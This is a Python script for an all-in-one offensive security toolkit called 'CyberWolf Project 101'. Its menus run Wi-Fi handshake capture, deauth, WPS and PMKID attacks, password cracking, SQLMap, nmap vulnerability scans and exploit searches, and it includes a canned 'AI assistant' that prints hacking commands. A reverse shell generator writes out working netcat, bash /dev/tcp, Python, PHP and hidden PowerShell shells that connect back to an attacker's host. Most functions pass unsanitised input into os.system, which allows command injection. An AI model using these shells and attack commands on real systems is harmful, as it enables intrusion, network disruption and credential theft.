#!/usr/bin/env python3
"""
🐺 CYBERWOLF PROJECT 101 - COMPLETE EDITION
15+ Advanced Security Tools | AI Assistant | All-in-One Platform
"""

import os
import sys
import time
import subprocess
import hashlib
import base64
import urllib.parse
from datetime import datetime
from rich.console import Console
from rich.table import Table
from rich.panel import Panel

console = Console()
VERSION = "8.0.0"
BRANDING = {'name': 'CyberWolf', 'emoji': '🐺', 'tagline': 'The Wolf Watches. The Wolf Protects.'}

class Project101Final:
    def __init__(self):
        self.setup_dirs()
    
    def setup_dirs(self):
        for d in ['reports', 'training', 'captured', 'payloads', 'wordlists']:
            os.makedirs(d, exist_ok=True)
    
    def banner(self):
        console.print(f"""
╔═══════════════════════════════════════════════════════════════════════════════╗
║           {BRANDING['emoji']} CYBERWOLF PROJECT 101 - COMPLETE EDITION {BRANDING['emoji']}            ║
║                      {BRANDING['tagline']}                      ║
║                                v{VERSION}                                ║
╚═══════════════════════════════════════════════════════════════════════════════╝
        """, style="bold green")
    
    # ==================== AI CHAT ASSISTANT ====================
    def ai_chat(self):
        console.print("\n[bold green]🤖 AI SECURITY ASSISTANT[/]\n")
        console.print("[dim]Ask about: wifi, mobile, web, passwords, exploits | Type 'exit' to quit[/]\n")
        
        while True:
            q = input("You: ").lower()
            if q in ['exit', 'quit']:
                break
            
            if 'wifi' in q:
                console.print("""
[green]🤖 WIFI HACKING:
  sudo airmon-ng start wlan0
  sudo airodump-ng wlan0mon
  sudo aireplay-ng -0 5 -a [BSSID] wlan0mon
  aircrack-ng -w wordlist.txt capture-01.cap
  # Without wordlist: reaver -i wlan0mon -b [BSSID] -K 1
[/]""")
            elif 'mobile' in q or 'android' in q:
                console.print("""
[green]🤖 MOBILE TESTING:
  adb devices
  adb install app.apk
  apktool d app.apk
  jadx -d output app.apk
  frida-ps -U
[/]""")
            elif 'web' in q or 'sql' in q:
                console.print("""
[green]🤖 WEB HACKING:
  sqlmap -u "http://target.com/page?id=1" --dbs
  gobuster dir -u https://target.com -w wordlist.txt
  nikto -h https://target.com
  whatweb https://target.com
[/]""")
            elif 'password' in q or 'hash' in q:
                console.print("""
[green]🤖 PASSWORD CRACKING:
  hashcat -m 1000 -a 0 hash.txt rockyou.txt
  hashcat -m 1000 -a 3 hash.txt ?d?d?d?d?d?d?d?d
  john hash.txt
  john --show hash.txt
[/]""")
            else:
                console.print("""
[green]🤖 I can help with:
- WiFi hacking (wifi)
- Mobile testing (mobile)
- Web hacking (web)
- Password cracking (password)
- Network scanning (network)
- Exploit development (exploit)

Type a topic to learn more!
[/]""")
        
        console.print("[yellow]🤖 Goodbye! Stay ethical![/]")
    
    # ==================== WIFI TOOLKIT ====================
    def wifi_toolkit(self):
        console.print("\n[bold cyan]📡 WIFI HACKING TOOLKIT[/]\n")
        console.print("1. Scan Networks")
        console.print("2. Capture Handshake")
        console.print("3. Crack with Wordlist")
        console.print("4. PMKID Attack (No clients)")
        console.print("5. WPS Pixie Dust")
        console.print("6. Deauth Attack")
        console.print("7. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            os.system("sudo airmon-ng start wlan0 2>/dev/null")
            os.system("sudo airodump-ng wlan0mon")
        elif choice == '2':
            bssid = input("BSSID: ")
            ch = input("Channel: ")
            os.system(f"sudo airodump-ng -c {ch} --bssid {bssid} -w capture wlan0mon")
        elif choice == '3':
            cap = input("CAP file: ")
            os.system(f"sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt {cap}")
        elif choice == '4':
            os.system("sudo hcxdumptool -i wlan0mon --enable_status=1 -o capture.pcapng")
            os.system("hcxpcaptool -z hash.txt capture.pcapng")
            console.print("[green]Hash saved! Run: hashcat -m 16800 hash.txt wordlist.txt[/]")
        elif choice == '5':
            bssid = input("BSSID: ")
            os.system(f"sudo reaver -i wlan0mon -b {bssid} -K 1")
        elif choice == '6':
            bssid = input("Target BSSID: ")
            os.system(f"sudo aireplay-ng -0 0 -a {bssid} wlan0mon")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== MOBILE TOOLKIT ====================
    def mobile_toolkit(self):
        console.print("\n[bold cyan]📱 MOBILE TESTING TOOLKIT[/]\n")
        console.print("1. List Devices")
        console.print("2. Install APK")
        console.print("3. Decompile APK")
        console.print("4. Extract Strings")
        console.print("5. Run Frida")
        console.print("6. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            os.system("adb devices")
        elif choice == '2':
            apk = input("APK path: ")
            os.system(f"adb install {apk}")
        elif choice == '3':
            apk = input("APK path: ")
            os.system(f"apktool d {apk}")
            console.print(f"[green]Decompiled to {apk.replace('.apk', '')}_decompiled/[/]")
        elif choice == '4':
            apk = input("APK path: ")
            os.system(f"strings {apk} | grep -iE 'password|api|token|secret|key'")
        elif choice == '5':
            app = input("App package (com.example.app): ")
            os.system(f"frida-ps -U")
            console.print(f"[yellow]Run: frida-trace -U -i 'CCCrypt*' {app}[/]")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== WEB TOOLKIT ====================
    def web_toolkit(self):
        console.print("\n[bold cyan]🌐 WEB HACKING TOOLKIT[/]\n")
        console.print("1. Subdomain Enumeration")
        console.print("2. Directory Bruteforce")
        console.print("3. SQLMap")
        console.print("4. Technology Detection")
        console.print("5. Nikto Scan")
        console.print("6. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            domain = input("Domain: ")
            os.system(f"sublist3r -d {domain}")
        elif choice == '2':
            url = input("URL: ")
            os.system(f"gobuster dir -u {url} -w /usr/share/wordlists/dirb/common.txt")
        elif choice == '3':
            url = input("URL with param (http://target.com/page?id=1): ")
            os.system(f"sqlmap -u '{url}' --batch --dbs")
        elif choice == '4':
            url = input("URL: ")
            os.system(f"whatweb {url}")
        elif choice == '5':
            url = input("URL: ")
            os.system(f"nikto -h {url}")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== PASSWORD TOOLKIT ====================
    def password_toolkit(self):
        console.print("\n[bold cyan]🔐 PASSWORD CRACKING TOOLKIT[/]\n")
        console.print("1. Hashcat Wordlist")
        console.print("2. Hashcat Brute Force")
        console.print("3. John the Ripper")
        console.print("4. Hash Identifier")
        console.print("5. Generate Wordlist (Crunch)")
        console.print("6. Back")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            hash_file = input("Hash file: ")
            os.system(f"hashcat -m 1000 -a 0 {hash_file} /usr/share/wordlists/rockyou.txt --show")
        elif choice == '2':
            hash_file = input("Hash file: ")
            console.print("[dim]Mask examples: ?d?d?d?d?d?d?d?d (8 digits), ?l?l?l?l?l?l (6 letters)[/]")
            mask = input("Mask: ")
            os.system(f"hashcat -m 1000 -a 3 {hash_file} {mask}")
        elif choice == '3':
            hash_file = input("Hash file: ")
            os.system(f"john {hash_file}")
            os.system(f"john --show {hash_file}")
        elif choice == '4':
            hash_input = input("Enter hash: ")
            if len(hash_input) == 32:
                console.print("[green]MD5 or NTLM[/]")
            elif len(hash_input) == 40:
                console.print("[green]SHA1[/]")
            elif len(hash_input) == 64:
                console.print("[green]SHA256[/]")
            else:
                console.print("[yellow]Unknown hash type[/]")
        elif choice == '5':
            min_len = input("Min length: ")
            max_len = input("Max length: ")
            chars = input("Characters (e.g., abc123): ")
            output = input("Output file: ")
            os.system(f"crunch {min_len} {max_len} {chars} -o wordlists/{output}")
            console.print(f"[green]Saved to wordlists/{output}[/]")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== NETWORK SCANNER ====================
    def network_scanner(self):
        console.print("\n[bold cyan]🌍 NETWORK SCANNER[/]\n")
        console.print("1. Quick Port Scan")
        console.print("2. Full Port Scan")
        console.print("3. OS Detection")
        console.print("4. Service Version")
        console.print("5. Vulnerability Scan")
        console.print("6. Live Host Discovery")
        console.print("7. Back")
        
        choice = input("\nChoice: ")
        target = input("Target IP/Range: ")
        
        if choice == '1':
            os.system(f"nmap -sV --top-ports 1000 {target}")
        elif choice == '2':
            os.system(f"nmap -p- {target}")
        elif choice == '3':
            os.system(f"nmap -O {target}")
        elif choice == '4':
            os.system(f"nmap -sV -sC {target}")
        elif choice == '5':
            os.system(f"nmap --script vuln {target}")
        elif choice == '6':
            os.system(f"nmap -sn {target}")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== EXPLOIT SEARCH ====================
    def exploit_search(self):
        console.print("\n[bold cyan]💀 EXPLOIT DATABASE SEARCH[/]\n")
        term = input("Search term (e.g., apache, windows, eternalblue): ")
        os.system(f"searchsploit {term} | head -30")
        input("\nPress Enter...")
    
    # ==================== REVERSE SHELL GENERATOR ====================
    def reverse_shell(self):
        console.print("\n[bold cyan]💀 REVERSE SHELL GENERATOR[/]\n")
        
        lhost = input("Your IP (LHOST): ")
        lport = input("Your Port (LPORT): ")
        
        shells = f"""
[green]Netcat:[/] nc -e /bin/sh {lhost} {lport}
[green]Bash:[/] bash -i >& /dev/tcp/{lhost}/{lport} 0>&1
[green]Python:[/] python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{lhost}",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
[green]PHP:[/] <?php exec('/bin/bash -c "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"'); ?>
[green]PowerShell:[/] powershell -NoP -NonI -W Hidden -Exec Bypass -Command $client = New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()
        """
        console.print(shells)
        
        save = input("\nSave to file? (y/n): ")
        if save.lower() == 'y':
            filename = f"payloads/shell_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            with open(filename, 'w') as f:
                f.write(shells)
            console.print(f"[green]Saved to {filename}[/]")
        
        input("\nPress Enter...")
    
    # ==================== ENCODING TOOL ====================
    def encoding_tool(self):
        console.print("\n[bold cyan]🔐 ENCODING/DECODING TOOL[/]\n")
        console.print("1. Base64")
        console.print("2. URL")
        console.print("3. MD5 Hash")
        console.print("4. SHA1/SHA256")
        console.print("5. ROT13")
        console.print("6. Hex")
        console.print("7. Binary")
        
        choice = input("\nChoice: ")
        text = input("Enter text: ")
        
        if choice == '1':
            encoded = base64.b64encode(text.encode()).decode()
            console.print(f"[green]Base64: {encoded}[/]")
            try:
                decoded = base64.b64decode(text).decode()
                console.print(f"[green]Decoded: {decoded}[/]")
            except:
                pass
        elif choice == '2':
            encoded = urllib.parse.quote(text)
            decoded = urllib.parse.unquote(text)
            console.print(f"[green]URL Encoded: {encoded}[/]")
            console.print(f"[green]URL Decoded: {decoded}[/]")
        elif choice == '3':
            md5 = hashlib.md5(text.encode()).hexdigest()
            console.print(f"[green]MD5: {md5}[/]")
        elif choice == '4':
            sha1 = hashlib.sha1(text.encode()).hexdigest()
            sha256 = hashlib.sha256(text.encode()).hexdigest()
            console.print(f"[green]SHA1: {sha1}\nSHA256: {sha256}[/]")
        elif choice == '5':
            result = ''.join(chr((ord(c) - 97 + 13) % 26 + 97) if c.islower() else c for c in text.lower())
            console.print(f"[green]ROT13: {result}[/]")
        elif choice == '6':
            hex_str = text.encode().hex()
            console.print(f"[green]Hex: {hex_str}[/]")
        elif choice == '7':
            binary = ' '.join(format(ord(c), '08b') for c in text)
            console.print(f"[green]Binary: {binary}[/]")
        
        input("\nPress Enter...")
    
    # ==================== DNS ENUMERATION ====================
    def dns_enum(self):
        console.print("\n[bold cyan]🌐 DNS ENUMERATION[/]\n")
        domain = input("Domain: ")
        
        for record in ['A', 'AAAA', 'MX', 'NS', 'TXT', 'SOA']:
            result = os.popen(f"dig {domain} {record} +short").read().strip()
            if result:
                console.print(f"[green]{record}: {result}[/]")
        
        input("\nPress Enter...")
    
    # ==================== WHOIS LOOKUP ====================
    def whois_lookup(self):
        console.print("\n[bold cyan]🔍 WHOIS LOOKUP[/]\n")
        target = input("Domain or IP: ")
        os.system(f"whois {target} | head -40")
        input("\nPress Enter...")
    
    # ==================== MAIN MENU ====================
    def show_menu(self):
        console.print(f"\n[bold cyan]{BRANDING['emoji']} COMPLETE MENU [/]\n")
        menu = [
            ("1", "🤖 AI Security Assistant"),
            ("2", "📡 WiFi Hacking Toolkit"),
            ("3", "📱 Mobile Testing Toolkit"),
            ("4", "🌐 Web Hacking Toolkit"),
            ("5", "🔐 Password Cracking Toolkit"),
            ("6", "🌍 Network Scanner"),
            ("7", "💀 Exploit Database Search"),
            ("8", "💀 Reverse Shell Generator"),
            ("9", "🔐 Encoding/Decoding Tool"),
            ("10", "🌐 DNS Enumeration"),
            ("11", "🔍 WHOIS Lookup"),
            ("12", "❌ Exit")
        ]
        for num, name in menu:
            console.print(f"  {num}. {name}")
    
    # ==================== RUN ====================
    def run(self):
        self.banner()
        
        console.print("\n[bold red]⚠️  AUTHORIZED USE ONLY ⚠️[/]")
        ans = input("Do you have permission? (yes/no): ")
        if ans.lower() not in ['yes', 'y']:
            console.print("[red]❌ Authorization required. Exiting.[/]")
            return
        
        while True:
            self.show_menu()
            choice = input(f"\n{BRANDING['emoji']} Choice: ")
            
            if choice == '1':
                self.ai_chat()
            elif choice == '2':
                self.wifi_toolkit()
            elif choice == '3':
                self.mobile_toolkit()
            elif choice == '4':
                self.web_toolkit()
            elif choice == '5':
                self.password_toolkit()
            elif choice == '6':
                self.network_scanner()
            elif choice == '7':
                self.exploit_search()
            elif choice == '8':
                self.reverse_shell()
            elif choice == '9':
                self.encoding_tool()
            elif choice == '10':
                self.dns_enum()
            elif choice == '11':
                self.whois_lookup()
            elif choice == '12':
                console.print(f"\n[red]{BRANDING['emoji']} {BRANDING['tagline']} Stay secure![/]")
                break
            else:
                console.print("[red]Invalid choice[/]")

if __name__ == "__main__":
    try:
        app = Project101Final()
        app.run()
    except KeyboardInterrupt:
        console.print(f"\n[yellow]{BRANDING['emoji']} Interrupted[/]")
    except Exception as e:
        console.print(f"[red]Error: {e}[/]")
